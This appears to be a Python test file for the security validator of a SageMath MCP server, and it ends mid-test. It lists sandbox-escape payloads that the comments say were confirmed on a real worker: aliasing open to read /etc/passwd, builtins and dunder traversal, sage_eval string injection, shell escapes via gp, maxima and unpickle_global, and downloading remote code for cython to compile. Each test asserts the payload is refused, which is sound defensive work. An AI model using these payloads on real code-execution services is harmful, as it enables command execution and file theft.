"""Adversarial tests for the AST policy.

Each payload here was confirmed to escape the sandbox on a real SageMath worker
before the hardening landed: the uid probes returned 1001 and the builtins
subscript wrote a file despite `open()` being documented as blocked.

These must fail against the unhardened validator. A security test that has never
failed is not evidence of anything.
"""

from __future__ import annotations

import ast

import pytest

from sagemath_mcp import scrub_catalog
from sagemath_mcp.allowlist import ALLOWED_CALLER_NAMES
from sagemath_mcp.imports import rewrite_permitted_imports
from sagemath_mcp.policy import SECURITY_POLICY, SecurityViolation
from sagemath_mcp.security import _bound_names, validate_module

# (id, payload). Every one of these reached outside the sandbox.
BYPASS_PAYLOADS = [
    ("os-in-namespace", "os.getuid()"),
    ("getattr-indirection", "getattr(os, 'getuid')()"),
    ("dunder-traversal", "().__class__.__bases__[0].__subclasses__()"),
    ("builtins-attribute", "__builtins__.__import__('os').getuid()"),
    ("builtins-subscript", "__builtins__['open']('/tmp/probe', 'w').write('escaped')"),
    ("sage-eval-string", "sage_eval(\"__import__('os').getuid()\")"),
    ("attribute-chain", "sage.misc.temporary_file.os.getuid()"),
]

# The README's security table claims these are blocked wholesale.
DOCUMENTED_AS_BLOCKED = [
    ("subprocess-run", "subprocess.run(['id'])"),
    ("subprocess-popen", "subprocess.Popen(['id'])"),
    ("pathlib-read", "pathlib.Path('/etc/passwd').read_text()"),
    ("socket-open", "socket.socket()"),
    ("shutil-copy", "shutil.copy('a', 'b')"),
    ("os-listdir", "os.listdir('/')"),
    ("os-environ", "os.environ"),
    ("os-chmod", "os.chmod('a', 511)"),
    ("sys-modules", "sys.modules"),
]


def _validate(code: str) -> None:
    validate_module(ast.parse(code), code=code, policy=SECURITY_POLICY)


@pytest.mark.parametrize(
    ("case_id", "payload"), BYPASS_PAYLOADS, ids=[c for c, _ in BYPASS_PAYLOADS]
)
def test_known_bypasses_are_rejected(case_id: str, payload: str) -> None:
    with pytest.raises(SecurityViolation):
        _validate(payload)


@pytest.mark.parametrize(
    ("case_id", "payload"), DOCUMENTED_AS_BLOCKED, ids=[c for c, _ in DOCUMENTED_AS_BLOCKED]
)
def test_documented_blocks_are_actually_enforced(case_id: str, payload: str) -> None:
    """What the README promises must be what the validator does."""
    with pytest.raises(SecurityViolation):
        _validate(payload)


# Legitimate work must keep working; over-blocking would be its own outage.
ALLOWED = [
    ("arithmetic", "2 + 2"),
    ("sage-symbolics", "var('x'); integrate(sin(x), x)"),
    # No imports here any more: those three cases moved to the trusted policy,
    # where the generated templates need them. A caller reaching factorial or
    # math.sqrt does it through the preloaded namespace, which is how the
    # documented examples were always written.
    ("sage-names-without-import", "factorial(5)"),
    ("stdlib-names-without-import", "sqrt(2)"),
    ("polynomial-ring-internals", "R = PolynomialRing(QQ, ['a', 'b']); R.gens()"),
    ("method-calls", "G = graphs.PetersenGraph(); G.chromatic_number()"),
    ("attribute-on-result", "matrix([[1,2],[3,4]]).determinant()"),
    ("comprehension", "[k**2 for k in range(5)]"),
    ("function-def", "def f(y):\n    return y + 1\nf(2)"),
]


@pytest.mark.parametrize(("case_id", "payload"), ALLOWED, ids=[c for c, _ in ALLOWED])
def test_legitimate_code_still_passes(case_id: str, payload: str) -> None:
    _validate(payload)


# Every spelling below reaches a forbidden builtin WITHOUT naming it in call
# position. The first two were reported as still exploitable after the initial
# hardening: both returned the first line of /etc/passwd, through evaluate_sage
# and through calculate_expression. Checking ast.Call.func alone is not enough --
# the name has to be rejected wherever it is referenced.
ALIASING_PAYLOADS = [
    ("alias-assignment", "f = open\nf('/etc/passwd').readline()"),
    ("lambda-default", "(lambda f=open: f('/etc/passwd').readline())()"),
    ("alias-getattr", "g = getattr\ng(os, 'getuid')()"),
    ("list-literal", "[open][0]('/etc/passwd').readline()"),
    ("tuple-literal", "(open,)[0]('/etc/passwd').read()"),
    ("dict-value", "{'k': open}['k']('/etc/passwd').read()"),
    ("comprehension", "[fn for fn in (open,)][0]('/etc/passwd').read()"),
    ("bare-reference", "open"),
    ("default-in-def", "def g(h=eval):\n    return h('1+1')\ng()"),
    ("conditional-alias", "f = open if True else print\nf('/etc/passwd')"),
    ("alias-sage-eval", "se = sage_eval\nse(\"__import__('os').getuid()\")"),
]


@pytest.mark.parametrize(
    ("case_id", "payload"), ALIASING_PAYLOADS, ids=[c for c, _ in ALIASING_PAYLOADS]
)
def test_forbidden_names_cannot_be_aliased(case_id: str, payload: str) -> None:
    with pytest.raises(SecurityViolation):
        _validate(payload)


def test_restricted_builtins_exclude_the_dangerous_ones() -> None:
    """The namespace backstop, independent of the AST rules.

    If a spelling ever slips past the validator again, the object should not be
    reachable in the first place.
    """
    from sagemath_mcp._sage_worker import _restricted_builtins

    available = _restricted_builtins()
    denied = (
        "open", "eval", "exec", "compile", "input", "globals", "locals", "vars",
    )
    for name in denied:
        assert name not in available, f"{name} is still reachable in the worker namespace"
    # Ordinary mathematics must keep working.
    # __import__ stays, and this asserts it deliberately: removing it was tried
    # for item 18 and broke Sage's Singular bindings with KeyError('__import__').
    for needed in ("abs", "len", "range", "sum", "int", "float", "print", "sorted", "__import__"):
        assert needed in available, f"{needed} was removed and normal code will break"


def test_restricted_builtins_exclude_private_ones(monkeypatch) -> None:
    """A builtin named `_like_this` is interpreter plumbing, not mathematics.

    Python 3.13 added `_IncompleteInputError`, a SyntaxError subclass the REPL
    uses. The allowlist generator skips every name with a leading underscore,
    so no regeneration will ever offer one, and withholding it (item 110) would
    leave it live for good. Removing it means the object is not there at all.
    Dunders stay: `__import__` and `__build_class__` are needed by Sage and by
    `class`.
    """
    import builtins

    from sagemath_mcp._sage_worker import _restricted_builtins

    monkeypatch.setattr(builtins, "_private_builtin", object(), raising=False)

    available = _restricted_builtins()

    assert "_private_builtin" not in available
    assert "__build_class__" in available


# Aliasing a forbidden MODULE, which the first alias fix did not cover: it
# checked forbidden call names only, so `m = os` still handed over the module.
MODULE_ALIAS_PAYLOADS = [
    ("bare module load", "os"),
    ("module alias", "m = os\nm.getuid()"),
    ("module alias via tuple", "(a, b) = (os, sys)\na.getuid()"),
    ("module in a container", "[os][0].getuid()"),
    ("module as a default", "(lambda m=os: m.getuid())()"),
    ("import-as alias", "from sage.all import os as m\nm.getuid()"),
    ("import-as under another name", "from sage.all import subprocess as sp"),
    ("sys alias", "s = sys\ns.modules"),
    ("shutil alias", "sh = shutil\nsh.rmtree('/tmp/x')"),
    ("socket alias", "sk = socket\nsk.socket()"),
    ("pathlib alias", "pl = pathlib\npl.Path('/etc/passwd').read_text()"),
    ("builtins alias", "b = builtins\nb.open('/etc/passwd')"),
]


@pytest.mark.parametrize(
    "label,payload", MODULE_ALIAS_PAYLOADS, ids=[p[0] for p in MODULE_ALIAS_PAYLOADS]
)
def test_module_aliases_are_blocked(label: str, payload: str) -> None:
    """`m = os` returned the container uid from real SageMath before this."""
    with pytest.raises(SecurityViolation):
        validate_module(ast.parse(payload), code=payload, policy=SECURITY_POLICY)


def test_forbidden_modules_are_absent_from_the_worker_namespace() -> None:
    """Second layer: even if a spelling slips past, there is nothing to bind.

    `from sage.all import *` binds os, sys and friends as ordinary globals.

    `operator` is the one exception and it is deliberate: it stays in the
    namespace so that `operator.le` resolves, while remaining a forbidden parent
    so that everything reached through it is refused *except* the arithmetic and
    comparison functions the policy names one at a time. The property this test
    protects is unchanged for it -- see
    `test_operator_is_a_subset_and_not_a_module`, which asserts that the module
    object cannot be bound and that an unlisted attribute is refused.
    """
    from sagemath_mcp._sage_worker import _build_namespace

    namespace = _build_namespace()
    permitted = {module for module, _ in SECURITY_POLICY.allowed_module_attributes}
    present = [
        name
        for name in SECURITY_POLICY.forbidden_attribute_parents
        if name in namespace and name not in permitted
    ]
    assert not present, f"forbidden modules reachable in the worker namespace: {present}"


def test_specialized_tool_rejects_an_aliased_payload() -> None:
    """The public path, not just the validator.

    calculate_expression embeds its argument into generated code that runs under
    the trusted policy, so a fragment that escapes validated_expression is not
    validated again downstream.
    """
    from fastmcp.exceptions import ToolError

    from sagemath_mcp.gates import validated_expression

    for payload in (
        "(lambda f=open: f('/etc/passwd').readline())()",
        "[os][0].getuid()",
        "(lambda m=os: m.getuid())()",
    ):
        with pytest.raises(ToolError, match="security policy"):
            validated_expression(payload)


def test_unparseable_fragments_are_screened_not_waved_through() -> None:
    """A fragment that will not parse used to skip validation entirely."""
    from fastmcp.exceptions import ToolError

    from sagemath_mcp.gates import validated_expression

    # Still accepted: the documented equation spelling is not a Python expression.
    assert validated_expression("x^2 - 1 = 0") == "x^2 - 1 = 0"
    # Screened at token level once no parse tree is available.
    with pytest.raises(ToolError):
        validated_expression("R.<a> = os.getuid()")


# --- Item 18: caller strings interpolated into TRUSTED code -----------------
# Generated code runs under trusted_policy(), which re-permits sage_eval because
# the helper templates are built on it. Any caller string reaching that code
# unvalidated is therefore arbitrary execution: sage_eval evaluates a string at
# runtime, where the AST validator cannot see it. These four parameters were
# interpolated raw, and each returned the container uid from real SageMath.

TRUSTED_INTERPOLATION_PAYLOAD = "sage_eval('__import__(\"os\").getuid()')"


def _trusted_cases():
    p = TRUSTED_INTERPOLATION_PAYLOAD
    return [
        ("graph_operation.graph", "graph_operation",
         {"graph": f"CompleteGraph({p})", "operation": "order"}),
        ("graph_operation.graph literal branch", "graph_operation",
         {"graph": f"{{0:[1]}} if {p} else {{0:[1]}}", "operation": "order"}),
        ("group_operation.group", "group_operation",
         {"group": f"SymmetricGroup({p})", "operation": "order"}),
        ("coding_theory_operation.code_type", "coding_theory_operation",
         {"code_type": f"HammingCode(GF(2), {p} - 998)", "operation": "dimension"}),
        ("polynomial_ring_operation.base_ring", "polynomial_ring_operation",
         {"base_ring": f"QQ if {p} else QQ", "ring_vars": ["x"],
          "polynomials": ["x^2-1"], "operation": "ideal_dimension"}),
        # verify_claim advertises that the claim passes the same gate as every
        # other fragment; this is that promise, exercised through the tool.
        ("verify_claim.claim", "verify_claim",
         {"claim": f"{p} == 0"}),
        ("verify_claim.claim scrubbed name", "verify_claim",
         {"claim": "unpickle_global('os','system')('id') == 0"}),
    ]


@pytest.mark.parametrize(
    "label,tool_name,kwargs", _trusted_cases(), ids=[c[0] for c in _trusted_cases()]
)
@pytest.mark.asyncio
async def test_trusted_templates_reject_sage_eval_payloads(
    label, tool_name, kwargs, monkeypatch
):
    """Rejected before the code is ever built, so no Sage runtime is needed."""
    from fastmcp.exceptions import ToolError

    from sagemath_mcp import runtime, server
    from sagemath_mcp.config import SageSettings
    from sagemath_mcp.manager import SageSessionManager

    from .conftest import FakeContext

    manager = SageSessionManager(SageSettings(force_python_worker=True))
    monkeypatch.setattr(runtime, "SESSION_MANAGER", manager)
    tool = getattr(server, tool_name)
    try:
        with pytest.raises(ToolError, match="security policy"):
            await tool(ctx=FakeContext("trusted-interp"), **kwargs)
    finally:
        await manager.shutdown()


def test_prelude_rejects_names_that_are_not_identifiers() -> None:
    """sage_prelude quotes each name into generated code.

    A name carrying a quote escapes that string literal, which is the same
    injection one level down.
    """
    from fastmcp.exceptions import ToolError

    from sagemath_mcp.prelude import sage_prelude

    with pytest.raises(ToolError):
        sage_prelude(["x', sage_eval('1+1'), 'y"])
    # Ordinary names still work.
    assert "'a'" in sage_prelude(["a"])


# --- Reaching a forbidden function through an attribute chain -----------------
# The name checks look at bare Name nodes and Call.func. `sage` is an allowed
# import root and none of its segments are forbidden, so the same function is
# reachable one dot further along: sage.misc.sage_eval.sage_eval(...) returned
# the container uid. The string is invisible to the validator, exactly as in
# item 18 -- only the path to it is different.
ATTRIBUTE_PATH_PAYLOADS = [
    ("sage.misc.sage_eval", "sage.misc.sage_eval.sage_eval('__import__(\"os\").getuid()')"),
    ("sage.all.sage_eval", "sage.all.sage_eval('1')"),
    ("sage.repl.preparse", "sage.repl.preparse.preparse('2^3')"),
    ("nested attribute eval", "sage.misc.sage_eval.sage_eval"),
    ("persist.load", "sage.misc.persist.load('/tmp/x')"),
]


@pytest.mark.parametrize(
    "label,payload", ATTRIBUTE_PATH_PAYLOADS, ids=[p[0] for p in ATTRIBUTE_PATH_PAYLOADS]
)
def test_forbidden_functions_are_blocked_through_attribute_paths(label, payload) -> None:
    with pytest.raises(SecurityViolation):
        validate_module(ast.parse(payload), code=payload, policy=SECURITY_POLICY)


# Sage's loaders execute code from a path -- and `load` accepts a URL, so this is
# remote code execution, not merely local file reading. Neither was forbidden.
LOADER_PAYLOADS = [
    ("load", "load('/tmp/payload.sage')"),
    ("attach", "attach('/tmp/payload.sage')"),
    ("load a URL", "load('https://example.invalid/payload.sage')"),
    ("aliased load", "runner = load\nrunner('/tmp/payload.sage')"),
]


@pytest.mark.parametrize("label,payload", LOADER_PAYLOADS, ids=[p[0] for p in LOADER_PAYLOADS])
def test_sage_loaders_are_blocked(label, payload) -> None:
    with pytest.raises(SecurityViolation):
        validate_module(ast.parse(payload), code=payload, policy=SECURITY_POLICY)


def test_ordinary_sage_attribute_use_still_works() -> None:
    """The gate is the final name, not the presence of a dot.

    Amended twice, and the second amendment is the interesting one.

    2026-09-19: this used to assert that `sage.functions.log.exp(1)` and
    `sage.rings.integer.Integer(5)` validate, on the theory that only the leaf
    matters. The security review showed that traversing `sage` at all is the
    hole -- the same chain shape reached
    `sage.misc.lazy_import.LazyImport('os','system')` -- so the root was
    refused outright and both spellings became boundaries.

    2026-09-20 (item 89): `sage.rings.integer.Integer(5)` validates again, and
    that is not a retreat from the first amendment. It is permitted because
    `sage.rings.integer` passes the star-export screen as a whole, which is the
    same basis on which `from sage.rings.integer import *` was already
    permitted and already binds `Integer`. The dotted form names the same
    object; refusing it never removed a capability, only a spelling.

    `sage.functions.log` is not a screened module, so that spelling stays
    refused -- the two halves of this test are now on opposite sides of the
    line, which is the clearest statement of where the line is.
    """
    for code in (
        "exp(1)",
        "matrix([[1, 2], [3, 4]]).determinant()",
        "Integer(5)",
        "plot(sin(x), (x, 0, 1)).matplotlib()",
        "sage.rings.integer.Integer(5)",
    ):
        validate_module(ast.parse(code), code=code, policy=SECURITY_POLICY)

    rooted = "sage.functions.log.exp(1)"
    with pytest.raises(SecurityViolation, match="not permitted"):
        validate_module(ast.parse(rooted), code=rooted, policy=SECURITY_POLICY)


# --- Sage's own dangerous helpers --------------------------------------------
# Sage's namespace is thousands of names deep and includes a compiler, a shell,
# a downloader and pickle. cython(get_remote_file(url)) is download, compile and
# execute in one expression, and none of it involved a name any rule mentioned.
SAGE_HELPER_PAYLOADS = [
    ("cython compiles code", "cython('print(1)')"),
    ("cython_lambda", "cython_lambda('int n', 'return n')"),
    ("fortran compiles code", "fortran('subroutine s\\nend')"),
    ("sh runs a shell", "sh('id')"),
    ("get_remote_file downloads", "get_remote_file('https://example.invalid/p.pyx')"),
    ("the whole chain", "cython(get_remote_file('https://example.invalid/p.pyx'))"),
    ("pickle load", "loads(b'')"),
    ("pickle dump", "dumps(1)"),
    ("save writes a file", "save(1, '/tmp/probe')"),
    ("db_save writes", "db_save(1, 'probe')"),
    ("trace debugger", "trace('1+1')"),
    ("via attribute path", "sage.misc.cython.cython('print(1)')"),
    ("shell via attribute", "sage.misc.sh.sh('id')"),
]


@pytest.mark.parametrize(
    "label,payload", SAGE_HELPER_PAYLOADS, ids=[p[0] for p in SAGE_HELPER_PAYLOADS]
)
def test_sage_helpers_that_execute_or_fetch_are_blocked(label, payload) -> None:
    with pytest.raises(SecurityViolation):
        validate_module(ast.parse(payload), code=payload, policy=SECURITY_POLICY)


def test_the_namespace_scrub_removes_a_modules_own_definitions() -> None:
    """The backstop, and the part that scales.

    Naming helpers in the policy gives a clear refusal; removing them by where
    they come from covers the one nobody has thought of, including anything a
    future Sage release adds to those modules. Exercised against a stdlib module
    so it runs without Sage.
    """
    from sagemath_mcp import _sage_worker

    names = scrub_catalog.dangerous_sage_names.__wrapped__ if hasattr(
        scrub_catalog.dangerous_sage_names, "__wrapped__"
    ) else scrub_catalog.dangerous_sage_names

    original = scrub_catalog.DANGEROUS_SAGE_MODULES
    original_list = scrub_catalog.DANGEROUS_SAGE_NAME_LIST
    try:
        scrub_catalog.DANGEROUS_SAGE_MODULES = ("json.encoder",)
        found = names()
        assert "JSONEncoder" in found, "a module's own definitions were not collected"

        # Stripping reads the baked-in list, not the derivation: that is what
        # keeps worker startup free.
        scrub_catalog.DANGEROUS_SAGE_NAME_LIST = frozenset({"JSONEncoder"})
        namespace = {"JSONEncoder": object(), "Integer": object()}
        removed = _sage_worker._strip_dangerous_sage_names(namespace)
        assert removed == 1
        assert "JSONEncoder" not in namespace
        assert "Integer" in namespace, "unrelated names must survive"
    finally:
        scrub_catalog.DANGEROUS_SAGE_MODULES = original
        scrub_catalog.DANGEROUS_SAGE_NAME_LIST = original_list


def test_the_scrub_only_takes_what_a_module_defines() -> None:
    """sage.misc.persist has Integer and ZZ in scope; removing those would break
    the mathematics this server exists to do."""

    original = scrub_catalog.DANGEROUS_SAGE_MODULES
    try:
        # json.encoder imports `re`; `re` is not defined there, so it must not
        # be collected merely for being in scope.
        scrub_catalog.DANGEROUS_SAGE_MODULES = ("json.encoder",)
        assert "re" not in scrub_catalog.dangerous_sage_names()
    finally:
        scrub_catalog.DANGEROUS_SAGE_MODULES = original


def test_the_scrub_ignores_a_module_it_cannot_import() -> None:
    """A missing module must not break startup."""

    original = scrub_catalog.DANGEROUS_SAGE_MODULES
    original_exports = scrub_catalog.EXTERNAL_INTERFACE_EXPORTS
    try:
        # Both sources must be neutralised: with Sage installed the interface
        # export list still contributes its 74 names, which is the point of it.
        scrub_catalog.DANGEROUS_SAGE_MODULES = ("definitely.not.a.module",)
        scrub_catalog.EXTERNAL_INTERFACE_EXPORTS = "definitely.not.a.module"
        assert scrub_catalog.dangerous_sage_names() == frozenset()
    finally:
        scrub_catalog.DANGEROUS_SAGE_MODULES = original
        scrub_catalog.EXTERNAL_INTERFACE_EXPORTS = original_exports


# --- Sage's interfaces to other CAS programs ---------------------------------
# Each spawns the real program, and those programs have their own shell escapes.
# gp('system("id > /tmp/x")') and maxima(...) both wrote a file as the container
# user -- arbitrary shell execution, from names no rule mentioned.
INTERFACE_PAYLOADS = [
    ("gp", "gp('system(\"id\")')"),
    ("maxima", "maxima('system(\"id\")')"),
    ("gap", "gap('Exec(\"id\")')"),
    ("singular", "singular('system(\"sh\")')"),
    ("octave", "octave('system(\"id\")')"),
    ("magma", "magma('System(\"id\")')"),
    ("a subprocess Sage", "sage0('__import__(\"os\").system(\"id\")')"),
]


@pytest.mark.parametrize(
    "label,payload", INTERFACE_PAYLOADS, ids=[p[0] for p in INTERFACE_PAYLOADS]
)
def test_external_cas_interfaces_are_blocked(label, payload) -> None:
    with pytest.raises(SecurityViolation):
        validate_module(ast.parse(payload), code=payload, policy=SECURITY_POLICY)


def test_the_interface_export_list_is_attributed_by_value_home() -> None:
    """Interface names are attributed by the value's own ``__module__``, not by
    the module that re-exports them.

    Monolithic ``sage.interfaces.all`` is 74 names, all interfaces, so adding the
    whole list is right there. passagemath's modularized ``sage.interfaces.all``
    re-exports ordinary mathematics -- ``Integer``, ``parent``, ``prod`` -- and
    adding those blind poisoned the danger set until nine star-export modules
    failed on a name like ``parent`` (REVIEW_ACTIONS 69). A name is kept unless
    it *provably* resolves to a home outside ``sage.interfaces``: a real
    interface lives under ``sage.interfaces`` (kept) or is an optional one absent
    from this runtime and fails to resolve (kept, conservatively); only a foreign
    re-export is dropped.
    """
    import sys
    import types


    fake = types.ModuleType("fake_interfaces_all")

    class RealInterface:  # lives under sage.interfaces -> kept
        pass

    RealInterface.__module__ = "sage.interfaces.fake"

    def ordinary_reexport():  # a foreign re-export like `parent` -> dropped
        pass

    ordinary_reexport.__module__ = "sage.structure.element"

    class LazyImport:  # an optional interface that cannot resolve -> kept
        def _get_object(self):
            raise ImportError("absent under this runtime")

    fake.RealInterface = RealInterface
    fake.ordinary_reexport = ordinary_reexport
    fake.absent_interface = LazyImport()

    original_exports = scrub_catalog.EXTERNAL_INTERFACE_EXPORTS
    original_modules = scrub_catalog.DANGEROUS_SAGE_MODULES
    sys.modules["fake_interfaces_all"] = fake
    try:
        scrub_catalog.EXTERNAL_INTERFACE_EXPORTS = "fake_interfaces_all"
        scrub_catalog.DANGEROUS_SAGE_MODULES = ()
        found = scrub_catalog.dangerous_sage_names()
        assert "RealInterface" in found, "an interface under sage.interfaces was dropped"
        assert "absent_interface" in found, "an unresolvable interface must be kept"
        assert "ordinary_reexport" not in found, "a foreign re-export must be dropped"
    finally:
        scrub_catalog.EXTERNAL_INTERFACE_EXPORTS = original_exports
        scrub_catalog.DANGEROUS_SAGE_MODULES = original_modules
        del sys.modules["fake_interfaces_all"]


# --- Imports re-create everything the namespace scrub removed ------------------
# The scrub takes dangerous helpers out of the worker namespace, but a caller who
# imports the module gets a fresh copy. Measured against real SageMath:
#   from sage.misc.cython import compile_and_load as f; f('print(1)')  compiled
#   from sage.interfaces.gp import Gp as P; P()('2+2')                 spawned GP
#   from sage.misc.persist import unpickle_global as f
#   f('os', 'system')('id')                                            ran a shell
# Aliasing hides the name from every rule, so the gate has to be the import.
IMPORT_PAYLOADS = [
    ("from-import aliased", "from sage.misc.cython import compile_and_load as f\nf('print(1)')"),
    ("interface class", "from sage.interfaces.gp import Gp as P\nP()('2+2')"),
    ("module alias", "import sage.misc.cython as c\nc.compile_and_load('x')"),
    ("unpickle_global to os.system",
     "from sage.misc.persist import unpickle_global as f\nf('os', 'system')('id')"),
    ("sage.all wholesale", "from sage.all import *"),
    ("plain sage", "import sage"),
    ("stdlib is not special", "import math\nmath.sqrt(4)"),
    ("io", "import io"),
]


@pytest.mark.parametrize("label,payload", IMPORT_PAYLOADS, ids=[p[0] for p in IMPORT_PAYLOADS])
def test_caller_code_cannot_import_anything(label, payload) -> None:
    """Callers get a preloaded namespace; they never need an import.

    Allowing `sage.*` was there for the generated prelude, and it handed callers
    the whole library back one import at a time.
    """
    with pytest.raises(SecurityViolation):
        validate_module(ast.parse(payload), code=payload, policy=SECURITY_POLICY)


def test_generated_code_may_still_import_what_its_templates_need() -> None:
    """The prelude does `from sage.all import *`; templates use base64 and io."""
    from sagemath_mcp.policy import trusted_policy

    for code in (
        "from sage.all import *\n1",
        "from sage.all import sage_eval\n1",
        "import sage.all as _sage_ns\n1",
        "import base64\n1",
        "import io\n1",
    ):
        validate_module(ast.parse(code), code=code, policy=trusted_policy())


def test_dangerous_module_paths_are_blocked_as_attributes_too() -> None:
    """Blocking the import is not enough if `sage` itself is in the namespace."""
    for code in (
        "sage.misc.persist.unpickle_global('os', 'system')",
        "sage.interfaces.gp.Gp()",
        "sage.misc.remote_file.get_remote_file('http://x/y')",
        "sage.repl.load.load_wrap('x')",
    ):
        with pytest.raises(SecurityViolation):
            validate_module(ast.parse(code), code=code, policy=SECURITY_POLICY)


def test_even_generated_code_may_not_import_a_forbidden_module() -> None:
    """The trusted policy relaxes sage_eval and the import allowlist, nothing else.

    `sage` is allowlisted there, and `from sage.all import os as m` binds the real
    os module under a name no later rule would recognise. Unreachable from caller
    code now that callers cannot import at all, which is exactly why it needs a
    test of its own.
    """
    from sagemath_mcp.policy import trusted_policy

    for code in (
        "from sage.all import os as m",
        "from sage.all import subprocess",
        "import sage.all\nfrom sage.all import sys as s",
    ):
        with pytest.raises(SecurityViolation, match="not permitted"):
            validate_module(ast.parse(code), code=code, policy=trusted_policy())


# --- Writing files through object methods -------------------------------------
# .save() was on the forbidden list; .dump(), .save_image() and .export_jmol()
# were not, and each wrote a real file. Matched by prefix now, because Sage's
# persistence API is longer than any list of names would stay.
PERSISTENCE_PAYLOADS = [
    ("dump", "(1/2).dump('/tmp/x')"),
    ("matrix dump", "matrix([[1,2],[3,4]]).dump('/tmp/x')"),
    ("save_image", "plot(sin(x), (x,0,1)).save_image('/tmp/x.png')"),
    ("export_jmol", "sphere((0,0,0), 1).export_jmol('/tmp/x.spt')"),
    ("savefig to a path", "plot(sin(x), (x,0,1)).matplotlib().savefig('/tmp/x.png')"),
    ("save", "plot(sin(x), (x,0,1)).save('/tmp/x.png')"),
]


@pytest.mark.parametrize(
    "label,payload", PERSISTENCE_PAYLOADS, ids=[p[0] for p in PERSISTENCE_PAYLOADS]
)
def test_caller_code_cannot_persist_to_disk(label, payload) -> None:
    with pytest.raises(SecurityViolation):
        validate_module(ast.parse(payload), code=payload, policy=SECURITY_POLICY)


def test_generated_plot_templates_may_still_render_to_a_buffer() -> None:
    """The plots render with .savefig(BytesIO) -- a prefix rule that broke that
    would take all three plotting tools with it."""
    from sagemath_mcp.policy import trusted_policy

    code = "_fig.savefig(_buf, format='png')"
    validate_module(ast.parse(code), code=code, policy=trusted_policy())


def test_a_caught_exception_name_is_readable() -> None:
    """`except ... as err` binds a name the caller then reads."""
    code = "try:\n    1 / 0\nexcept ZeroDivisionError as err:\n    str(err)"
    validate_module(ast.parse(code), code=code, policy=SECURITY_POLICY)


def test_var_with_a_non_literal_argument_declares_nothing() -> None:
    """`var(name)` cannot be read statically, so it binds nothing.

    The names it makes at runtime land in the session namespace, and the worker
    reports those on the next call -- so this refuses only within the snippet
    that made them, which is the honest answer for a static check.
    """
    label = "t"  # noqa: F841 - mirrors the caller code below
    code = "label = 't'\nvar(label)\nlabel"
    validate_module(ast.parse(code), code=code, policy=SECURITY_POLICY)

    # And a literal still declares, including several at once.
    code = "var('p q')\np + q"
    validate_module(ast.parse(code), code=code, policy=SECURITY_POLICY)


def test_a_binding_primitive_cannot_launder_a_name_across_calls() -> None:
    """Session trust is what validated code BOUND, not what the namespace gained.

    `lazy_import('os', 'system')` reads no forbidden name: it binds one. Trusting
    the namespace diff meant call one created the binding and call two read it
    back as "the caller's own" -- and ran a shell. Recording static bindings from
    approved code closes that for every such primitive, including any not yet
    found.
    """
    created = _bound_names(ast.parse("lazy_import('os', 'system')"))
    assert "system" not in created, (
        "a name created by a call, not an assignment, must not count as bound"
    )

    # An assignment does count, which is what keeps stateful sessions working.
    assert "total" in _bound_names(ast.parse("total = 1 + 1"))
    assert {"p", "q"} <= _bound_names(ast.parse("var('p q')"))


@pytest.mark.parametrize(
    "payload",
    [
        "lazy_import('os', 'system')",
        "unpickle_function(b'x')",
        "pickle_function(sin)",
        "load_session('/tmp/x')",
        "save_session('/tmp/x')",
        "set_verbose_files('/tmp/x')",
    ],
)
def test_binding_and_pickle_primitives_are_gone(payload: str) -> None:
    """Each was reachable, and each is a way to execute or persist."""
    with pytest.raises(SecurityViolation):
        validate_module(ast.parse(payload), code=payload, policy=SECURITY_POLICY)


def test_a_binding_cannot_authorize_a_dunder() -> None:
    """The gap the allowlist leaves, and why it is closed at the source.

    Every name live in the worker namespace is on the allowlist except nine
    dunders (`__builtins__`, `__import__`, `__build_class__`, ...). A caller
    binding is trusted without consulting the allowlist, so a binding that never
    executes -- `if False: __builtins__ = 1`, or `except ValueError as
    __builtins__`, which binds without ever naming the object -- would authorize
    reading the real one, and `__builtins__['__import__']('os')` is a shell.

    Reading a dunder is independently blocked, so this was defence in depth
    rather than a hole. But that made the whole allowlist rest on a rule
    elsewhere, and on the accident that nothing non-dunder sits in the gap. A
    name a caller may not read is not a name their binding may authorize.
    """
    for code in (
        "if False:\n    __builtins__ = 1",
        "try:\n    raise ValueError()\nexcept ValueError as __builtins__:\n    pass",
        "for __import__ in []:\n    pass",
        "def __build_class__():\n    pass",
        "import os as __loader__",
    ):
        bound = _bound_names(ast.parse(code))
        assert not any(name.startswith("__") for name in bound), (
            f"{code!r} authorized a dunder: {sorted(bound)}"
        )

    # The ordinary case is untouched: real bindings still authorize their names.
    assert "total" in _bound_names(ast.parse("total = 1"))
    assert "err" in _bound_names(
        ast.parse("try:\n    pass\nexcept ValueError as err:\n    pass")
    )


def test_the_preparsers_scratch_name_is_written_but_never_readable() -> None:
    """`f(x) = x^2 + 1` -- and the one dunder that has to survive the rule.

    Sage's preparser expands its function-definition syntax into

        __tmp__=var("x"); f = symbolic_expression(...).function(x)

    and this server validates the *preparsed* source, so the blanket dunder ban
    refused the first syntax in the Sage tutorial. `V(r) = -1/r` is how a
    physicist writes a potential; the refusal was not a corner case, and no test
    in the suite used the form.

    The relaxation is one name in one context. A store cannot leak anything --
    the value written is the caller's own -- while a load can, so `__tmp__` is
    writable and unreadable, and every other dunder stays refused in both.
    """
    # Exactly what SageMath 10.9's preparser emits for `f(x) = x^2 + 1`.
    preparsed = (
        '__tmp__=var("x"); f = symbolic_expression(x**Integer(2) + Integer(1)).function(x)'
    )
    validate_module(ast.parse(preparsed), code=preparsed, policy=SECURITY_POLICY)

    # Reading it back is not part of the deal, in any position.
    for payload in (
        "__tmp__",
        "y = __tmp__",
        "print(__tmp__)",
        "[__tmp__ for _ in range(1)]",
    ):
        with pytest.raises(SecurityViolation, match="dunder"):
            validate_module(ast.parse(payload), code=payload, policy=SECURITY_POLICY)

    # And no other dunder gained a write. `__builtins__ = {...}` is a store.
    for payload in (
        "__builtins__ = 1",
        "__class__ = 1",
        "__loader__, __tmp__ = 1, 2",
        "for __builtins__ in []:\n    pass",
    ):
        with pytest.raises(SecurityViolation, match="dunder"):
            validate_module(ast.parse(payload), code=payload, policy=SECURITY_POLICY)

    # The relaxation is a store of that one name, not an attribute of it:
    # `obj.__tmp__ = v` is still an attribute write on a dunder.
    with pytest.raises(SecurityViolation, match="dunder"):
        validate_module(ast.parse("f.__tmp__ = 1"), code="f.__tmp__ = 1", policy=SECURITY_POLICY)


def test_a_never_executed_binding_still_cannot_reach_a_blocked_name() -> None:
    """The other half: static binding is deliberately an over-approximation.

    `_bound_names` does not ask whether the assignment runs -- it cannot, short
    of executing the code. So the guarantee has to come from the other side:
    authorizing a name must never be enough to reach an object the caller could
    not otherwise have.
    """
    module = ast.parse("if False:\n    __builtins__ = 1\n__builtins__['__import__']('os')")
    with pytest.raises(SecurityViolation, match="dunder"):
